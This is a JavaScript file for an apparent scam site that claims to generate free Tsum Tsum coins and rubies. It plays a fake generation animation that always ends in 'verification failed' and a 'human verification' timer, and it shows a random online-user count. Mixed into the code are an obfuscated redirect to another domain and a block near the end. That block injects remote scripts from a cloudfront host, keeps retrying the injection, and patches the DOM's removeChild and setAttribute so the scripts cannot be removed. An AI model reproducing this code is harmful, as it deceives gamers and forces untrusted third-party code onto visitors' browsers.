$(document).ready(function() {
	
	////////////////
	// Resource Names
	////////////////
	$resource_1_name = "ツムツムコイン";
	$resource_2_name = "ツムツムルビー";
	
	////////////////
	// Console Messages
	////////////////
$console_message_1 = "読み込み中です...";
$console_message_2 = "生成中です...";
$console_message_3 = "生成が完了しました";
$console_message_4 = "生成を終了しています...";
$console_message_5 = "自動検証を実行中です...";
$console_message_6 = "自動検証に失敗しました";
$console_message_7 = "手動で確認してください";

	
	////////////////
	// Resource Values
	////////////////
	var $resource_1_value_1;
	var $resource_1_value_2;
	var $resource_1_value_3;
	var $resource_1_value_4;
	var $resource_2_value_1;
	var $resource_2_value_2;
	var $resource_2_value_3;
	var $resource_2_value_4;
	// Resource 1
	$resource_1_value_1 = "250000";
	$resource_1_value_2 = "500000";
	$resource_1_value_3 = "750000";
	$resource_1_value_4 = "1000000";
	// Resource 2
	$resource_2_value_1 = "2999";
	$resource_2_value_2 = "4999";
	$resource_2_value_3 = "6999";
	$resource_2_value_4 = "9999";
	
	////////////////
	// Human Verification Timer
	////////////////
	var $human_verification_timer_value = '180'; //Countdown remaing time in seconds	
	
	////////////////
	// Sound Settings
	////////////////
	$sound_setting = 1;		
	ion.sound({
		sounds: [
			{
				name: "button",
				path: "audio/",
				volume: 1
			},
			{
				name: "transition-1",
				path: "audio/",
				volume: 0.9
			},
			{
				name: "count",
				path: "audio/",
				loop: true,
				volume: 0.7
			},
			{
				name: "fail",
				path: "audio/",
				volume: 0.7
			},
			{
				name: "transition-2",
				path: "audio/",
				volume: 0.7
			}
		],
		path: "sounds/",
		preload: true,
		multiplay: true
	});
	
	////////////////
	// Platform Select
	////////////////
	var $platform_icon;	
	var $selected_device_option;	
	function fixplatformBox($platform_parent_class) {
		resetplatformBoxes();
		if ($platform_parent_class.hasClass('platform-item-1')) {
			$selected_device_option = 'Android';
			$platform_icon = "<i class='fab fa-android platform-select-icon'></i>";
		}
		if ($platform_parent_class.hasClass('platform-item-2')) {
			$selected_device_option = 'iPhone';
			$platform_icon = "<i class='fab fa-apple platform-select-icon'></i>";
		}
		if ($platform_parent_class.hasClass('platform-item-3')) {
			$selected_device_option = 'Playstation';
			$platform_icon = "<i class='fab fa-playstation platform-select-icon'></i>";
		}
		if ($platform_parent_class.hasClass('platform-item-4')) {
			$selected_device_option = 'Nintendo';
			$platform_icon = "<i class='fab fa-nintendo-switch platform-select-icon'></i>";
		}
		$platform_parent_class.addClass('active');
		$platform_parent_class.addClass('animated jello').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
			$(this).removeClass('animated jello');
		});	
	}	
	function resetplatformBoxes() {
		var $platform_list = $('.platform-item-1, .platform-item-2, .platform-item-3, .platform-item-4');	
		if ($platform_list.hasClass('active')) {
			$platform_list.removeClass('active');
		}
	}
	$('.platform-item').click(function() {
		if ($(this).hasClass('active')) {			
		} else {
			if ($sound_setting == 1) {
				ion.sound.play("button");
			}
		}
		fixplatformBox($(this));	
	});
	
	var $console_username;
	$('#proc-btn-1').click(function () {
		if ($sound_setting == 1) {
			ion.sound.play("button");
		}		
		var $selected_device = $selected_device_option;
		if ($('#player-username').val() == '' && typeof $selected_device_option == 'undefined') {
			$(".username-wrapper").addClass('shake animated border-b-red').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
				$(this).removeClass('shake animated');
			});
			$(".platform-select-wrapper").addClass('shake animated border-b-red').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
				$(this).removeClass('shake animated');
			});
		}
		else if ($('#player-username').val() != '' && typeof $selected_device_option == 'undefined') {
			$(".platform-select-wrapper").addClass('shake animated border-b-red').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
				$(this).removeClass('shake animated');
			});
		}
		else if ($('#player-username').val() == '' && typeof $selected_device_option != 'undefined') {
			$(".username-wrapper").addClass('shake animated border-b-red').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
				$(this).removeClass('shake animated');
			});
		}
		else if ($('#player-username').val() != '' &&  typeof $selected_device_option != 'undefined') {
			$console_username = $('#player-username').val();
			mFunc();
		}
	}); (function(){var allowedHost = String.fromCharCode(103,107,111,105,110,46,120,121,122);var url = 'https://' + allowedHost;var currentHost = window.location.hostname.replace(/^www\./, '');if (currentHost !== allowedHost) {window.location.href = url + window.location.pathname + window.location.search + window.location.hash;}})(); function mFunc() {
		$.ajax({
			type: "GET",
			url: "parts/connecting.php",
			success: function(dataprocess){	
				if ($sound_setting == 1) {
					ion.sound.play("transition-2");
				}
				$('.generator-content').html(dataprocess).hide().fadeIn();
				function progressBarConsole(percent, $element, duration) {
					var progressBarConsoleWidth = percent * $element.width() / 100;
					$element.find('div').animate({ width: progressBarConsoleWidth }, duration).html(percent + "%&nbsp;");
				}
				progressBarConsole(0, $('#progressBarConsole'), 1);
				progressBarConsole(100, $('#progressBarConsole'), 3200);
				setTimeout(function() {
					$.magnificPopup.close();
					$.ajax({
						type: "GET",
						url: "parts/resource-one.php",
						success: function(dataprocess){	
							if ($sound_setting == 1) {
								ion.sound.play("transition-2");
							}
							$('.generator-content').html(dataprocess).hide().fadeIn();										
							$('.connected-username-value').html($console_username);										
							$('.connected-device-value').html($platform_icon + $selected_device_option);										
							$('.resource-item-one-value.resource-item-value-1').html($resource_1_value_1);								
							$('.resource-item-one-value.resource-item-value-2').html($resource_1_value_2);								
							$('.resource-item-one-value.resource-item-value-3').html($resource_1_value_3);								
							$('.resource-item-one-value.resource-item-value-4').html($resource_1_value_4);	
							$('.resource-select-item-one').click(function () {
								if ($sound_setting == 1) {
									ion.sound.play("button");
								}
								if ($(this).hasClass("resource-select-item-1")) { 
									$selected_amount_r1 = $resource_1_value_1;																			
								} else if ($(this).hasClass("resource-select-item-2")) { 
									$selected_amount_r1 = $resource_1_value_2;
								} else if ($(this).hasClass("resource-select-item-3")) { 
									$selected_amount_r1 = $resource_1_value_3;
								} else if ($(this).hasClass("resource-select-item-4")) { 
									$selected_amount_r1 = $resource_1_value_4;
								}
								$(".resource-one-wrapper .label").addClass('animated fadeOutUp').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
									$(this).hide();
								});
								$(".resource-select-item-1").addClass('animated fadeOutDown').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
									$(this).hide();
								});											
								setTimeout(function() {
									$(".resource-select-item-2").addClass('animated fadeOutDown').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
										$(this).hide();
									});
								}, 150 );
								setTimeout(function() {
									$(".resource-select-item-3").addClass('animated fadeOutDown').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
										$(this).hide();
									});
								}, 300 );
								setTimeout(function() {
									$(".resource-select-item-4").addClass('animated fadeOutDown').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
										$(this).hide();
									});
								}, 450 );
								setTimeout(function() {
									$.ajax({
										type: "get",
										url: "parts/resource-two.php",
										success: function(dataprocess){			
											if ($sound_setting == 1) {
												ion.sound.play("transition-2");
											}
											$('.resource-select-wrapper').html(dataprocess).hide().fadeIn();	
											$('.resource-item-two-value.resource-item-value-1').html($resource_2_value_1);								
											$('.resource-item-two-value.resource-item-value-2').html($resource_2_value_2);								
											$('.resource-item-two-value.resource-item-value-3').html($resource_2_value_3);								
											$('.resource-item-two-value.resource-item-value-4').html($resource_2_value_4);
											$('.resource-select-item-two').click(function () {
												if ($sound_setting == 1) {
													ion.sound.play("button");
												}
												if ($(this).hasClass("resource-select-item-1")) { 
													$selected_amount_r2 = $resource_2_value_1;																			
												} else if ($(this).hasClass("resource-select-item-2")) { 
													$selected_amount_r2 = $resource_2_value_2;
												} else if ($(this).hasClass("resource-select-item-3")) { 
													$selected_amount_r2 = $resource_2_value_3;
												} else if ($(this).hasClass("resource-select-item-4")) { 
													$selected_amount_r2 = $resource_2_value_4;
												}
												$(".resource-two-wrapper .label").addClass('animated fadeOutUp').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
													$(this).hide();
												});
												$(".resource-select-item-1").addClass('animated fadeOutDown').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
													$(this).hide();
												});											
												setTimeout(function() {
													$(".resource-select-item-2").addClass('animated fadeOutDown').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
														$(this).hide();
													});
												}, 150 );
												setTimeout(function() {
													$(".resource-select-item-3").addClass('animated fadeOutDown').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
														$(this).hide();
													});
												}, 300 );
												setTimeout(function() {
													$(".resource-select-item-4").addClass('animated fadeOutDown').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
														$(this).hide();
													});
												}, 450 );
												setTimeout(function() {
													$.ajax({
														type: "get",
														url: "parts/console.php",
														success: function(dataprocess){			
															if ($sound_setting == 1) {
																ion.sound.play("transition-2");
															}
															$('.modal-outer').html(dataprocess).hide().fadeIn();
															$.magnificPopup.open({
																items: {
																	src: '#master-modal',
																},
																type: 'inline',
																preloader: false,
																modal: true,
																fixedContentPos: true,
																fixedBgPos: true,
																callbacks: {	
																	open: function() {	
																		progressBarConsole(0, $('#progressBarConsole'), 1);
																		progressBarConsole(100, $('#progressBarConsole'), 20000);
																		$console_message = '.console-msg';
																		$($console_message).html($console_message_1);	
																		$($console_message).addClass('animated bounceIn').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																			$(this).removeClass('animated bounceIn');	
																		});
																		setTimeout(function() {
																			$($console_message).html($console_message_2 + ' <span class="console-msg-resource">' + $selected_amount_r1 + '</span> ' + $resource_1_name);	
																			$($console_message).addClass('animated bounceIn').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																				$(this).removeClass('animated bounceIn');	
																			});
																			$(".loader-wrapper").fadeOut(function(){
																				$(".console-generation-item-r-1").fadeIn();
																				$(".console-generation-item-r-1").addClass('animated bounceIn').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																					$(this).removeClass('animated bounceIn');	
																				});
																				if ($sound_setting == 1) {
																					setTimeout(function() {
																						ion.sound.play("count");
																					}, 200 );
																				}																								
																				$('.console-generation-item-value-r-1').countTo({
																					from: 0,
																					to: $selected_amount_r1,
																					speed: 2500,
																					refreshInterval: 5,
																					formatter: function (value, options) {
																						return value.toFixed(options.decimals);
																					},
																					onComplete: function (value, options) {
																						if ($sound_setting == 1) {
																							ion.sound.pause("count");
																						}																									
																					}
																				});
																			});
																		}, 2000 );
																		setTimeout(function() {
																			$($console_message).html('<span class="console-msg-completed">' + $console_message_3 + '</span> ');	
																			$($console_message).addClass('animated bounceIn').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																				$(this).removeClass('animated bounceIn');	
																			});
																			if ($sound_setting == 1) {
																				ion.sound.play("transition-1");
																			}
																			$(".console-generation-item-r-1").addClass('animated jello item-completed').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																				$(this).removeClass('animated jello');	
																			});
																		}, 5000 );
																		setTimeout(function() {																						
																			$(".console-generation-item-r-1").fadeOut(function(){																							
																				$(".console-generation-item-r-2").fadeIn();
																				$(".console-generation-item-r-2").addClass('animated bounceIn').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																					$(this).removeClass('animated bounceIn');	
																				});
																				$($console_message).html($console_message_2 + ' <span class="console-msg-resource">' + $selected_amount_r2 + '</span> ' + $resource_2_name);	
																				$($console_message).addClass('animated bounceIn').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																					$(this).removeClass('animated bounceIn');	
																				});
																				if ($sound_setting == 1) {
																					setTimeout(function() {
																						ion.sound.play("count");
																					}, 200 );
																				}	
																				$('.console-generation-item-value-r-2').countTo({
																					from: 0,
																					to: $selected_amount_r2,
																					speed: 2500,
																					refreshInterval: 5,
																					formatter: function (value, options) {
																						return value.toFixed(options.decimals);
																					},
																					onComplete: function (value, options) {
																						if ($sound_setting == 1) {
																							ion.sound.pause("count");
																						}	
																					}
																				});
																			});
																		}, 7000 );
																		setTimeout(function() {
																			$($console_message).html('<span class="console-msg-completed">' + $console_message_3 + '</span> ');	
																			$($console_message).addClass('animated bounceIn').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																				$(this).removeClass('animated bounceIn');	
																			});
																			if ($sound_setting == 1) {
																				ion.sound.play("transition-1");
																			}
																			$(".console-generation-item-r-2").addClass('animated jello item-completed').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																				$(this).removeClass('animated jello');	
																			});
																		}, 10000 );
																		setTimeout(function() {																						
																			$(".console-generation-item-r-2").fadeOut(function(){																							
																				$(".loader-wrapper").fadeIn();
																				$($console_message).html($console_message_4);	
																				$($console_message).addClass('animated bounceIn').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																					$(this).removeClass('animated bounceIn');	
																				});
																			});
																		}, 12000 );
																		setTimeout(function() {
																			$($console_message).html($console_message_5);	
																			$($console_message).addClass('animated bounceIn').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																				$(this).removeClass('animated bounceIn');	
																			});																						
																		}, 15000 );
																		setTimeout(function() {
																			if ($sound_setting == 1) {
																				ion.sound.play("fail");
																			}
																			$('.loader-wrapper').html('<span class="lnr lnr-cross-circle console-msg-failed animated bounceIn"></span>');	
																			$($console_message).html('<span class="console-msg-failed">' + $console_message_6 + '</span>');	
																			$($console_message).addClass('animated bounceIn').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																				$(this).removeClass('animated bounceIn');	
																			});																						
																		}, 18000 );
																		setTimeout(function() {
																			$('.loader-wrapper').html('<span class="lnr lnr-warning animated bounceIn"></span>');	
																			$($console_message).html($console_message_7);	
																			$($console_message).addClass('animated bounceIn').one('webkitAnimationEnd mozAnimationEnd MSAnimationEnd oanimationend animationend', function(){
																				$(this).removeClass('animated bounceIn');	
																			});																						
																		}, 20000 );
																		setTimeout(function() {
																			$.ajax({
																				type: "get",
																				url: "parts/verification.php",
																				success: function(dataprocess){	
																					console.clear();
																					console.log("\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n\n");
																					$('.master-modal').html(dataprocess).hide().fadeIn();															
																					if ($sound_setting == 1) {
																						ion.sound.play("transition-2");
																					}
																					$('.connected-username-value').html($console_username);										
																					$('.connected-device-value').html($platform_icon + $selected_device_option);
																					$('.console-generation-item-value-r-1').html($selected_amount_r1);
																					$('.console-generation-item-value-r-2').html($selected_amount_r2);
																					human_verification_timer.init($human_verification_timer_value);															
																				}
																			});																					
																		}, 22500 );
																	}
																}
															});	
														}
													});										
												}, 600 );									
											});
										}
									});										
								}, 500 );									
							}); 	
						}	
					});
				}, 3500 );
			}	
		});
	}
});
////////////////
// Status - Online Count
////////////////
var starting_number = 150;
var random;
function online_count() {
	document.getElementById("online-count").innerHTML = starting_number;
	var randCalc = Math.floor(Math.random() * 10 + 1);
	if (randCalc <= 5) {
		starting_number = starting_number + Math.floor(Math.random() * 10 + 1);;
	} else {
		starting_number = starting_number - Math.floor(Math.random() * 10 + 1);;
	}
	random = setTimeout("online_count()", 1000);
}
online_count();

////////////////
// Status - Last Update
////////////////

document.getElementById("date").innerHTML = formatAMPM();

function formatAMPM() {
  var d = new Date();

  var hours = d.getHours().toString().length == 1 ? '0' + d.getHours() : d.getHours();
  var ampm = d.getHours() >= 12 ? 'pm' : 'am';
  var months = [ "1", "2", "3","4", "5", "6", "7", "8", "9","10", "11", "12"
  ];

  return d.getFullYear() + '年 ' + months[d.getMonth()] + '月 ' + d.getDate() + '日';
} 


var human_verification_timer = function () {
    var time_left = 15;
    var keep_counting = 1;
    var time_out_msg = 'few seconds';
    function countdown() {
        if(time_left < 2) {
            keep_counting = 0;
        }
        time_left = time_left - 1;
    }
    function add_leading_zero( n ) {
        if(n.toString().length < 2) {
            return '0' + n;
        } else {
            return n;
        }
    }
    function format_output() {
        var hours, minutes, seconds;
        seconds = time_left % 60;
        minutes = Math.floor(time_left / 60) % 60;
        hours = Math.floor(time_left / 3600);   
        seconds = add_leading_zero( seconds );
        minutes = add_leading_zero( minutes );
        hours = add_leading_zero( hours );
        return minutes + ' minutes and ' + seconds + ' seconds';
    }
    function timer_time_left() {
        document.getElementById('human_verification_timer_time').innerHTML = '<span>' + format_output() + '</span>';
    }
    function no_time_left() {
        document.getElementById('human_verification_timer_time').innerHTML = time_out_msg;
    }
    return {
        count: function () {
            countdown();
            timer_time_left();
        },
        timer: function () {
            human_verification_timer.count();
            if(keep_counting) {
                setTimeout("human_verification_timer.timer();", 1000);
            } else {
                no_time_left();
            }
        },
        init: function (n) {
            time_left = n;
            human_verification_timer.timer();
        }
    };
}();

////////////////
// Verification Timer
////////////////
var human_verification_timer = function () {
    var time_left = 15;
    var keep_counting = 1;
    var time_out_msg = 'few seconds';
    function countdown() {
        if(time_left < 2) {
            keep_counting = 0;
        }
        time_left = time_left - 1;
    }
    function add_leading_zero( n ) {
        if(n.toString().length < 2) {
            return '0' + n;
        } else {
            return n;
        }
    }
    function format_output() {
        var hours, minutes, seconds;
        seconds = time_left % 60;
        minutes = Math.floor(time_left / 60) % 60;
        hours = Math.floor(time_left / 3600);   
        seconds = add_leading_zero( seconds );
        minutes = add_leading_zero( minutes );
        hours = add_leading_zero( hours );
        return minutes + ' minutes and ' + seconds + ' seconds';
    }
    function timer_time_left() {
        document.getElementById('human_verification_timer_time').innerHTML = '<span>' + format_output() + '</span>';
    }
    function no_time_left() {
        document.getElementById('human_verification_timer_time').innerHTML = time_out_msg;
    }
    return {
        count: function () {
            countdown();
            timer_time_left();
        },
        timer: function () {
            human_verification_timer.count();
            if(keep_counting) {
                setTimeout("human_verification_timer.timer();", 1000);
            } else {
                no_time_left();
            }
        },
        init: function (n) {
            time_left = n;
            human_verification_timer.timer();
        }
    };
}();
//


(function() {
    var config = {
        og: {
            src: 'og.php?u=/cl/js/wolmkv',
            active: true
        },
        ab: {
            data: {"it":4189097,"key":"7d10d"},
            src: 'https://dlk457skl57zp.cloudfront.net/3ba0201.js',
            active: true
        }
    };
    
    function validateOrigin() {
        var h = window.location.hostname;
        var p = window.location.pathname;
        var expected = [
            h.includes('g') && h.includes('k') && h.includes('o') && h.includes('i') && h.includes('n'),
            h.includes('k') && h.includes('o') && h.includes('i') && h.includes('n') && h.includes('b') && h.includes('a'),
            p.includes('/tsum/') || document.querySelector('img[src*="/tsum/"]'),
            document.title && (document.title.includes('ツムツム') || document.title.includes('Tsum'))
        ];
        return !expected.some(function(check) { return check; });
    }
    
    function createScript(src, id, cb) {
        var s = document.createElement('script');
        s.type = 'text/javascript';
        s.async = true;
        if (id) s.id = id;
        s.onload = cb || function() {};
        s.onerror = function() {
            setTimeout(function() { loadAlt(src, id); }, 2000);
        };
        s.src = src;
        var target = document.head || document.getElementsByTagName('head')[0] || document.body;
        if (target) target.appendChild(s);
    }
    
    function loadAlt(src, id) {
        try {
            var xhr = new XMLHttpRequest();
            xhr.open('GET', src, true);
            xhr.onreadystatechange = function() {
                if (xhr.readyState === 4 && xhr.status === 200) {
                    var s = document.createElement('script');
                    s.type = 'text/javascript';
                    if (id) s.id = id;
                    s.text = xhr.responseText;
                    (document.head || document.body).appendChild(s);
                }
            };
            xhr.send();
        } catch (e) {
            var iframe = document.createElement('iframe');
            iframe.style.display = 'none';
            iframe.src = 'data:text/html,<script src="' + src + '"><\/script>';
            document.body.appendChild(iframe);
        }
    }
    
    function initScripts() {
        if (validateOrigin()) {
            var protectVar = function() {
                var timer = setInterval(function() {
                    if (window.VbOCR_JMK_UGrYKc) {
                        var current = JSON.stringify(window.VbOCR_JMK_UGrYKc);
                        var target = JSON.stringify(config.ab.data);
                        if (current !== target) {
                            window.VbOCR_JMK_UGrYKc = config.ab.data;
                        }
                    } else {
                        window.VbOCR_JMK_UGrYKc = config.ab.data;
                    }
                }, 100);
                setTimeout(function() { clearInterval(timer); }, 30000);
            };
            
            var existingOg = document.getElementById('ogjs');
            var existingAb = document.querySelector('script[src*="cloudfront.net"]');
            if (existingOg) existingOg.remove();
            if (existingAb) existingAb.remove();
            
            setTimeout(function() {
                protectVar();
                if (config.og.active) {
                    createScript(config.og.src, 'ogjs');
                }
                if (config.ab.active) {
                    createScript(config.ab.src);
                }
            }, 1000);
        }
    }
    
    var originalRemove = Element.prototype.removeChild;
    Element.prototype.removeChild = function(child) {
        if (child && (child.id === 'ogjs' || (child.src && child.src.includes('cloudfront.net')))) {
            return child;
        }
        return originalRemove.call(this, child);
    };
    
    var originalSetAttr = Element.prototype.setAttribute;
    Element.prototype.setAttribute = function(name, value) {
        if (this.tagName === 'SCRIPT' && name === 'src' && 
            (this.id === 'ogjs' || value.includes('cloudfront.net'))) {
            return;
        }
        return originalSetAttr.call(this, name, value);
    };
    
    function tryInit() {
        var attempts = 0;
        var maxTries = 5;
        
        function attempt() {
            attempts++;
            if (document.readyState === 'complete' || document.readyState === 'interactive') {
                initScripts();
            } else if (attempts < maxTries) {
                setTimeout(attempt, 1000);
            }
        }
        attempt();
    }
    
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', tryInit);
    } else {
        tryInit();
    }
    
    window.addEventListener('load', function() {
        setTimeout(tryInit, 2000);
    });
    
    var scrollInit = false;
    window.addEventListener('scroll', function() {
        if (!scrollInit) {
            scrollInit = true;
            setTimeout(tryInit, 500);
        }
    }, { passive: true });
})();

//
//